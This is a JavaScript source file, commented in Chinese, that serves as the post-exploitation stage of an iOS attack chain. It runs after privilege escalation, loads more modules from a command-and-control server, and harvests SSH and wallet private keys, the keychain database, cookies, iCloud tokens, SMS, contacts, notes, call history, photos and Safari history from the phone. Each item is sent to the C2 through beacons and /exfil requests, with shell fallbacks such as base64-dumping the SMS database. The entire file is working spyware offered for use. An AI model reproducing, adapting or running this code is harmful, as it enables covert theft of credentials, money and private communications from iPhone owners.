/**
 * pe_harvest_now.js — PE成功瞬间毫秒级收割
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 在pe_main成功后立即注入。零延迟，自动收割，不等cmd/poll。
 *
 * 策略:
 *   1. 检测PE原语就绪 (fcall/p.read64/execShell)
 *   2. 加载原生FS + App发现 + 自动收割引擎
 *   3. 立即执行smartHarvest → 自动分类25类数据 → 回传C2
 *   4. 收割完成后启动beacon_poll (正常C2命令轮询)
 *
 * 集成点: 在coruna_16x/loader.js, coruna_17x/loader.js,
 *         rce_ff_v4.js, ghb_godkiller_loader.js 的pe_main加载后
 *         立即用 <script> 标签加载本文件, 替换原来的setTimeout延迟。
 */
(function() {
  'use strict';
  var C2 = (typeof location !== 'undefined' && location.origin) || '';
  var START = Date.now();

  function L(msg) {
    try { new Image().src = C2 + '/checkin?type=sdk&msg=' + encodeURIComponent('instant_harvest|' + msg) + '&t=' + Date.now(); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); return true; } catch(e) { L('inj_err:' + (tag||'') + ':' + (e.message||'').slice(0,60)); return false; }
  }

  // 已收割标记
  if (globalThis._INSTANT_HARVEST_DONE) return;
  globalThis._INSTANT_HARVEST_DONE = true;

  L('start');

  // Step 1: 检测原语
  var hasPrimitive = !!(typeof fcall === 'function') ||
                     !!(window.p && typeof window.p.fcall === 'function') ||
                     !!(typeof execShell === 'function') ||
                     !!(typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');

  if (!hasPrimitive) {
    L('no_primitive');
    // 轮询等待原语 (最多10秒)
    var pollN = 0;
    var pollId = setInterval(function() {
      pollN++;
      hasPrimitive = !!(typeof fcall === 'function') ||
                     !!(window.p && typeof window.p.fcall === 'function') ||
                     !!(typeof execShell === 'function') ||
                     !!(typeof Native !== 'undefined' && typeof Native.callSymbol === 'function');
      if (hasPrimitive) {
        clearInterval(pollId);
        L('primitive_ready:' + (pollN * 100) + 'ms');
        doHarvest();
      } else if (pollN > 100) {
        clearInterval(pollId);
        L('timeout_10s');
      }
    }, 100);
    return;
  }

  L('primitive_ok');
  doHarvest();

  // Step 2: 加载收割栈 + 立即执行9类数据收割
  function doHarvest() {
    // 确保fcall全局可用
    if (!globalThis.fcall && window.p && typeof window.p.fcall === 'function') {
      globalThis.fcall = function() { return window.p.fcall.apply(window.p, arguments); };
    }

    // ── 层0: 基础桥接 (确保nativeReadFile/nativeListDir可用) ──
    var nb = getJS('/client/native_bridge_universal.js');
    if (nb) { inject(nb, 'bridge:' + nb.length + 'b'); }

    // ── 层1: 原生文件系统 ──
    var fs = getJS('/client/native_ios_fs.js');
    if (fs) { inject(fs, 'fs'); L('fs_ok'); } else { L('fs_miss'); }

    // ── 层2: App发现 ──
    var apps = getJS('/client/native_app_discovery.js');
    if (apps) { inject(apps, 'apps'); L('apps_ok'); } else { L('apps_miss'); }

    // ── 层3: 自动收割引擎 ──
    var exp = getJS('/client/native_fs_explorer.js');
    if (exp) { inject(exp, 'exp'); L('exp_ok'); } else { L('exp_miss'); }

    // ═══════════════════════════════════════════════════
    // 9类数据毫秒级收割 — 每条独立执行, 失败不影响其他
    // ═══════════════════════════════════════════════════

    // 1️⃣ 私钥文件 + 密钥文件 (最高优先级)
    harvestPrivateKeys();

    // 2️⃣ 身份登入凭证 (keychain + token + session)
    harvestCredentials();

    // 3️⃣ 全局收割系统文件 (smartHarvest 自动发现25类)
    harvestGlobalFiles();

    // 4️⃣ 短信 + 通讯录 + 备忘录 (系统数据库)
    harvestSystemData();

    // 5️⃣ 相册10张
    harvestPhotos10();

    // 6️⃣ 隐私文件 (浏览器/Safari/定位)
    harvestPrivacyFiles();

    // Step 3: 启动beacon_poll
    setTimeout(function() {
      try {
        var bp = getJS('/client/beacon_poll.js');
        if (bp) inject(bp, 'bp');
      } catch(e) {}
    }, 2000);
  }

  // ── 1️⃣ 私钥文件 + 密钥文件 ──
  function harvestPrivateKeys() {
    L('h1_keys');
    try {
      // SSH私钥
      var sshPaths = [];
      if (typeof nativeFindFiles === 'function') {
        sshPaths = nativeFindFiles('/var/mobile/', '*id_rsa*', 6)
          .concat(nativeFindFiles('/var/mobile/', '*id_ed25519*', 6))
          .concat(nativeFindFiles('/var/mobile/', '*id_ecdsa*', 6))
          .concat(nativeFindFiles('/var/root/', '*id_rsa*', 5))
          .concat(nativeFindFiles('/var/root/', '*id_ed25519*', 5));
      }
      // 钱包私钥
      var walletPaths = [];
      if (typeof nativeFindFiles === 'function') {
        walletPaths = nativeFindFiles('/var/mobile/', 'wallet*.json', 6)
          .concat(nativeFindFiles('/var/mobile/', 'keystore*', 6))
          .concat(nativeFindFiles('/var/mobile/', 'seed*.txt', 6))
          .concat(nativeFindFiles('/var/mobile/', 'private_key*', 6))
          .concat(nativeFindFiles('/var/mobile/', 'secret_phrase*', 6))
          .concat(nativeFindFiles('/var/mobile/', 'recovery_phrase*', 6))
          .concat(nativeFindFiles('/var/mobile/', '*.pem', 5))
          .concat(nativeFindFiles('/var/mobile/', '*.key', 5));
      }
      // .env文件 (含API密钥)
      var envPaths = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/mobile/', '.env*', 6).concat(nativeFindFiles('/var/mobile/', '.npmrc', 6)) : [];
      // 读取每个私钥文件
      var allPaths = sshPaths.concat(walletPaths).concat(envPaths);
      for (var i = 0; i < allPaths.length && i < 20; i++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var data = nativeReadFile(allPaths[i], 32768);
            if (data && data.length > 0) {
              _exfil('private_key', { path: allPaths[i], size: data.length });
            }
          }
        } catch(e) {}
      }
      L('h1_done:' + allPaths.length + ' keys found');
    } catch(e) { L('h1_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 2️⃣ 身份登入凭证 ──
  function harvestCredentials() {
    L('h2_creds');
    try {
      // keychain-2.db
      var kcPaths = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/', 'keychain-2.db', 4) : [];
      for (var k = 0; k < kcPaths.length; k++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var kcData = nativeReadFile(kcPaths[k], 1048576);
            if (kcData && kcData.length > 0) _exfil('keychain_db', { path: kcPaths[k], size: kcData.length });
          }
        } catch(e) {}
      }
      // Cookies + Safari
      var cookiePaths = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/mobile/Library/', 'Cookies.binarycookies', 4) : [];
      for (var c = 0; c < cookiePaths.length; c++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var ckData = nativeReadFile(cookiePaths[c], 524288);
            if (ckData && ckData.length > 0) _exfil('cookies', { path: cookiePaths[c], size: ckData.length });
          }
        } catch(e) {}
      }
      // iCloud token
      var icPath = '/var/mobile/Library/Accounts/Accounts3.sqlite';
      if (typeof nativeReadFile === 'function') {
        var icData = nativeReadFile(icPath, 262144);
        if (icData && icData.length > 0) _exfil('icloud_token', { path: icPath, size: icData.length });
      }
      L('h2_done:' + kcPaths.length + ' keychains');
    } catch(e) { L('h2_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 3️⃣ 全局收割系统文件 ──
  function harvestGlobalFiles() {
    L('h3_global');
    try {
      if (typeof smartHarvest === 'function') {
        var manifest = smartHarvest({
          includeMedia: false,
          maxFileSize: 10485760,
          exfilMode: 'inline'
        });
        L('h3_done:' + (manifest.exfilCount||0) + 'files_' + ((manifest.totalBytes||0)/1048576).toFixed(1) + 'MB');
      } else if (typeof nativeAppDiscovery !== 'undefined') {
        // smartHarvest不可用时的回退
        if (typeof nativeListApps === 'function') {
          var appList = nativeListApps();
          _exfil('app_list', appList.slice(0, 100));
        }
        L('h3_fallback');
      } else {
        // 最小回退: 用execShell
        if (typeof execShell === 'function') {
          var out = execShell('find /var/mobile/Containers -name "*.sqlite" -o -name "*.db" -o -name "*.plist" 2>/dev/null | head -100');
          if (out) _exfil('file_list', out);
        }
        L('h3_shell_fallback');
      }
    } catch(e) { L('h3_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 4️⃣ 短信 + 通讯录 + 备忘录 ──
  function harvestSystemData() {
    L('h4_system');
    try {
      // 短信数据库
      var smsPath = '/var/mobile/Library/SMS/sms.db';
      if (typeof nativeReadFile === 'function') {
        var smsData = nativeReadFile(smsPath, 524288);
        if (smsData && smsData.length > 0) _exfil('sms_db', { path: smsPath, size: smsData.length });
      } else if (typeof execShell === 'function') {
        var smsOut = execShell('cat "' + smsPath + '" 2>/dev/null | base64 | head -c 100000');
        if (smsOut) _exfil('sms_b64', smsOut);
      }

      // 通讯录
      var abPath = '/var/mobile/Library/AddressBook/AddressBook.sqlitedb';
      if (typeof nativeReadFile === 'function') {
        var abData = nativeReadFile(abPath, 524288);
        if (abData && abData.length > 0) _exfil('contacts_db', { path: abPath, size: abData.length });
      }
      // 备选通讯录路径
      var abAlt = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/mobile/Library/', 'AddressBook*.sqlitedb', 3) : [];
      for (var a = 0; a < abAlt.length; a++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var abd = nativeReadFile(abAlt[a], 524288);
            if (abd && abd.length > 0) _exfil('contacts_alt', { path: abAlt[a], size: abd.length });
          }
        } catch(e) {}
      }

      // 备忘录
      var notePaths = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/mobile/', 'Notes.sqlite', 5).concat(nativeFindFiles('/var/mobile/', 'NoteStore.sqlite', 5)) : [];
      for (var n = 0; n < notePaths.length; n++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var noteData = nativeReadFile(notePaths[n], 524288);
            if (noteData && noteData.length > 0) _exfil('notes_db', { path: notePaths[n], size: noteData.length });
          }
        } catch(e) {}
      }

      // 通话记录
      var callPath = '/var/mobile/Library/CallHistoryDB/CallHistory.storedata';
      if (typeof nativeReadFile === 'function') {
        var callData = nativeReadFile(callPath, 262144);
        if (callData && callData.length > 0) _exfil('call_history', { path: callPath, size: callData.length });
      }

      L('h4_done');
    } catch(e) { L('h4_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 5️⃣ 相册10张 ──
  function harvestPhotos10() {
    L('h5_photos');
    try {
      var dcimPaths = typeof nativeFindFiles === 'function' ?
        nativeFindFiles('/var/mobile/Media/DCIM/', 'IMG_*.JPG', 2)
          .concat(nativeFindFiles('/var/mobile/Media/DCIM/', 'IMG_*.PNG', 2))
          .concat(nativeFindFiles('/var/mobile/Media/DCIM/', 'IMG_*.HEIC', 2))
          .concat(nativeFindFiles('/var/mobile/Media/DCIM/', 'IMG_*.MOV', 2)) : [];

      // 只取最新10张 (按文件名排序, 大的IMG_序号通常是新的)
      dcimPaths.sort().reverse();
      var top10 = dcimPaths.slice(0, 10);

      for (var p = 0; p < top10.length; p++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var photoData = nativeReadFile(top10[p], 5242880); // 5MB max per photo
            if (photoData && photoData.length > 0) {
              _exfil('photo_' + (p+1), { path: top10[p], size: photoData.length });
            }
          }
        } catch(e) {}
      }

      // 备用: 用现有的ghb_photos_10模块
      var photoMod = getJS('/client/ghb_photos_10.js');
      if (photoMod && photoMod.length > 100) inject(photoMod, 'photos_mod');

      L('h5_done:' + top10.length + ' photos from ' + dcimPaths.length + ' found');
    } catch(e) { L('h5_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 6️⃣ 隐私文件 ──
  function harvestPrivacyFiles() {
    L('h6_privacy');
    try {
      // Safari隐私数据
      var privacyTargets = [
        '/var/mobile/Library/Safari/Bookmarks.db',
        '/var/mobile/Library/Safari/History.db',
        '/var/mobile/Library/Safari/BrowserState.db',
        '/var/mobile/Library/Cookies/Cookies.binarycookies',
        '/var/mobile/Library/Preferences/com.apple.MobileSafari.plist'
      ];
      for (var t = 0; t < privacyTargets.length; t++) {
        try {
          if (typeof nativeReadFile === 'function') {
            var pd = nativeReadFile(privacyTargets[t], 524288);
            if (pd && pd.length > 0) _exfil('privacy_' + t, { path: privacyTargets[t], size: pd.length });
          }
        } catch(e) {}
      }
      // 备用: 用现有的ghb_privacy_files模块
      var privMod = getJS('/client/ghb_privacy_files.js');
      if (privMod && privMod.length > 100) inject(privMod, 'privacy_mod');

      L('h6_done');
    } catch(e) { L('h6_err:' + (e.message||'').slice(0,60)); }
  }

  // ── 外传 ──
  function _exfil(type, data) {
    try {
      var payload = JSON.stringify({ type: type, ts: Date.now(), data: data });
      if (typeof sendBeacon === 'function') {
        sendBeacon({ type: 'harvest', category: type, payload: payload });
      } else {
        try {
          new Image().src = C2 + '/exfil?type=' + encodeURIComponent(type) + '&t=' + Date.now();
        } catch(e) {}
      }
    } catch(e) {}
  }

})();
